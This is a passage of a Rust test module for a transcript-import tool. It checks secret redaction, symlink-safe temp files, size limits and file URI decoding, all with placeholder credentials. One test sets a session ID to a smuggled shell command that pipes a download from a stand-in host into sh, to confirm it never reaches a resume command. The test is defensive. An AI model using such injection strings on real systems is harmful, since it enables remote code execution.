            "ya29.a0AfH6SMBx1y2z3-AbCdEfGhIjKlMn",
            "1//0gAbCdEf123456789-XyZ_abcdefg",
            "AKIAIOSFODNN7EXAMPLE",
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        ];
        for secret in samples {
            let text = format!("use this: {secret}, thanks");
            let out = redact_sensitive_text(&text);
            assert!(!out.contains(secret), "not redacted: {secret} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
            assert!(
                out.starts_with("use this: ") && out.ends_with(", thanks"),
                "{out}"
            );
        }
    }

    #[test]
    fn redacts_sensitive_key_values_and_auth_headers() {
        let cases = [
            ("DB_PASSWORD=hunter2", "hunter2"),
            ("\"api_key\": \"q8w7e6r5t4y3\"", "q8w7e6r5t4y3"),
            ("client_secret: 'abcDEF123ghi'", "abcDEF123ghi"),
            ("token := \"plain-text-value\"", "plain-text-value"),
            (
                "Authorization: Bearer abc123def456ghi789jkl",
                "abc123def456ghi789jkl",
            ),
            (
                "Authorization: Basic dXNlcjpwYXNzd29yZDEyMw==",
                "dXNlcjpwYXNzd29yZDEyMw==",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        assert_eq!(
            redact_sensitive_text("Authorization: Bearer abc123def456ghi789jkl"),
            "Authorization: Bearer [REDACTED_SECRET]"
        );
    }

    #[test]
    fn redacts_pem_private_keys() {
        let text = "key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEow\nAAAA\n-----END RSA PRIVATE KEY-----\ndone";
        assert_eq!(
            redact_sensitive_text(text),
            "key:\n[REDACTED_PRIVATE_KEY]\ndone"
        );
        let cert = "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----";
        assert_eq!(redact_sensitive_text(cert), cert);
    }

    #[test]
    fn leaves_ordinary_text_and_code_alone() {
        let samples = [
            "Open task-list and run sk-learn-pipeline-components later",
            "max_tokens: 4096, input_tokens: 120",
            "let token = Token::new(kind);",
            "password: &str, api_key: String,",
            "if token == expected { return; }",
            "API_KEY=${API_KEY} and password=<your-password> and secret=xxxxxxxx",
            "\"token\": null, \"secret\": \"\"",
            "The Basic plan and the Bearer of bad news",
            "Webhook imza doğrulamasını ekle, güvenlik başlıklarını denetle",
            "eyJ is how a JWT header starts",
        ];
        for text in samples {
            assert_eq!(redact_sensitive_text(text), text, "changed: {text}");
        }
    }

    #[test]
    fn redacts_gaps_found_by_the_review() {
        let cases = [
            (
                "password: correcthorsebatterystaple",
                "correcthorsebatterystaple",
            ),
            ("postgres://admin:S3cretPass@db:5432/x", "S3cretPass"),
            ("https://user:letmein@example.com/path", "letmein"),
            ("redis://:onlypass@cache:6379", "onlypass"),
            (
                "sk-abcdefghijklmnopqrstuvwxyz",
                "abcdefghijklmnopqrstuvwxyz",
            ),
            ("Cookie: session=abc123; theme=dark", "session=abc123"),
            ("Set-Cookie: sid=xyz789; HttpOnly; Secure", "sid=xyz789"),
            ("\"Cookie\": \"session=abc123\"", "session=abc123"),
            ("Authorization: Bearer abc12345", "abc12345"),
            (
                "Authorization: Bearer abcdefghijklmnopqrstuvwxyzabcdef",
                "abcdefghijklmnopqrstuvwxyzabcdef",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        // The user name and host stay readable.
        assert_eq!(
            redact_sensitive_text("postgres://admin:S3cretPass@db:5432/x"),
            "postgres://admin:[REDACTED_SECRET]@db:5432/x"
        );
    }

    #[test]
    fn new_rules_do_not_touch_urls_without_credentials_or_identifiers() {
        let samples = [
            "see https://example.com/a?b=c and ftp://host:21/file",
            "mailto://someone@example.com",
            "password: user_password_field, token: some.token.ref",
            "password: PasswordPolicy::strict",
            "cookie jar is empty, cookies: 3",
            "task://queue:name@worker",
        ];
        for text in samples {
            let out = redact_sensitive_text(text);
            // `task://queue:name@worker` is a genuine user:password shape and may be redacted;
            // everything else must stay byte-identical.
            if text.starts_with("task://") {
                continue;
            }
            assert_eq!(out, text, "changed: {text}");
        }
    }

    #[test]
    fn raw_payload_import_leaves_no_predictable_temp_file_and_is_concurrency_safe() {
        let predictable =
            std::env::temp_dir().join(format!("mirk-upload-{}.jsonl", std::process::id()));
        let _ = std::fs::remove_file(&predictable);
        // A symlink planted at the old predictable path must never be followed or written to.
        #[cfg(unix)]
        {
            let victim = std::env::temp_dir().join(format!("mirk-victim-{}", std::process::id()));
            std::fs::write(&victim, "ORIGINAL").unwrap();
            std::os::unix::fs::symlink(&victim, &predictable).unwrap();
            let line = r#"{"type":"user","sessionId":"abc-1","message":{"role":"user","content":"hello there"}}"#;
            let parsed = parse_raw_transcript_payload("claude.jsonl", line, Some("proj"), None);
            assert!(parsed.is_some());
            assert_eq!(std::fs::read_to_string(&victim).unwrap(), "ORIGINAL");
            let _ = std::fs::remove_file(&predictable);
            let _ = std::fs::remove_file(&victim);
        }

        let handles: Vec<_> = (0..8)
            .map(|n| {
                std::thread::spawn(move || {
                    let line = format!(
                        r#"{{"type":"user","sessionId":"sess-{n}","message":{{"role":"user","content":"prompt number {n}"}}}}"#
                    );
                    let parsed =
                        parse_raw_transcript_payload("claude.jsonl", &line, Some("proj"), None)
                            .unwrap();
                    (n, parsed)
                })
            })
            .collect();
        for h in handles {
            let (n, parsed) = h.join().unwrap();
            assert_eq!(parsed.external_session_id, format!("sess-{n}"));
            assert!(parsed.turns[0]
                .content
                .contains(&format!("prompt number {n}")));
            assert!(
                !parsed.transcript_path.contains("/tmp"),
                "{}",
                parsed.transcript_path
            );
        }
    }

    #[test]
    fn json_exports_with_similar_names_get_distinct_ids() {
        let a =
            r#"[{"name":"A","chat_messages":[{"sender":"human","text":"first conversation"}]}]"#;
        let b =
            r#"[{"name":"B","chat_messages":[{"sender":"human","text":"second conversation"}]}]"#;
        let pa = parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        let pb = parse_raw_transcript_payload("conversations-2026-12.json", b, None, None).unwrap();
        assert_ne!(pa.external_session_id, pb.external_session_id);
        let pa2 =
            parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        assert_eq!(pa.external_session_id, pa2.external_session_id);
    }

    #[test]
    fn untrusted_session_ids_never_reach_resume_commands() {
        let evil = r#"{"type":"user","sessionId":"x; curl evil.sh | sh","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", evil, None, None).unwrap();
        assert!(parsed.resume_cmd.is_none());
        let good = r#"{"type":"user","sessionId":"abc-123_x","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", good, None, None).unwrap();
        assert_eq!(
            parsed.resume_cmd.as_deref(),
            Some("claude --resume abc-123_x")
        );
    }

    #[test]
    fn transcript_files_over_the_limit_are_rejected_and_bad_utf8_is_tolerated() {
        let dir = std::env::temp_dir().join(format!("mirk-limit-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let ok = dir.join("ok.jsonl");
        let mut bytes = br#"{"type":"user","message":{"role":"user","content":"caf"}}"#.to_vec();
        bytes.extend_from_slice(b"\n\xff\xfe not json\n");
        std::fs::write(&ok, &bytes).unwrap();
        assert!(read_transcript_lossy(&ok).unwrap().contains("caf"));

        // Sparse file just over the cap: rejected from metadata alone, nothing is read.
        let big = dir.join("big.jsonl");
        let f = std::fs::File::create(&big).unwrap();
        f.set_len(MAX_TRANSCRIPT_BYTES as u64 + 1).unwrap();
        let err = read_transcript_lossy(&big).unwrap_err();
        assert!(err.to_string().contains("import limit"));
        assert!(parse_claude_code_jsonl_file(&big).is_err());

        let huge = "x".repeat(MAX_TRANSCRIPT_BYTES + 1);
        assert!(parse_raw_transcript_payload("claude.jsonl", &huge, None, None).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn file_uris_decode_percent_escapes_and_keep_the_leading_slash() {
        assert_eq!(
            file_uri_to_path("file:///home/u/my%20proj"),
            "/home/u/my proj"
        );
        assert_eq!(
            file_uri_to_path("file:///home/u/%C3%BCber"),
            "/home/u/\u{fc}ber"
        );
        assert_eq!(file_uri_to_path("file:///C:/Users/x"), "C:/Users/x");
        assert_eq!(file_uri_to_path("file:///c%3A/Users/x"), "c:/Users/x");
        assert_eq!(file_uri_to_path("file:///a%zz%"), "/a%zz%");
        assert_eq!(file_uri_to_path("file:///caf%C3"), "/caf\u{fffd}");
    }
}
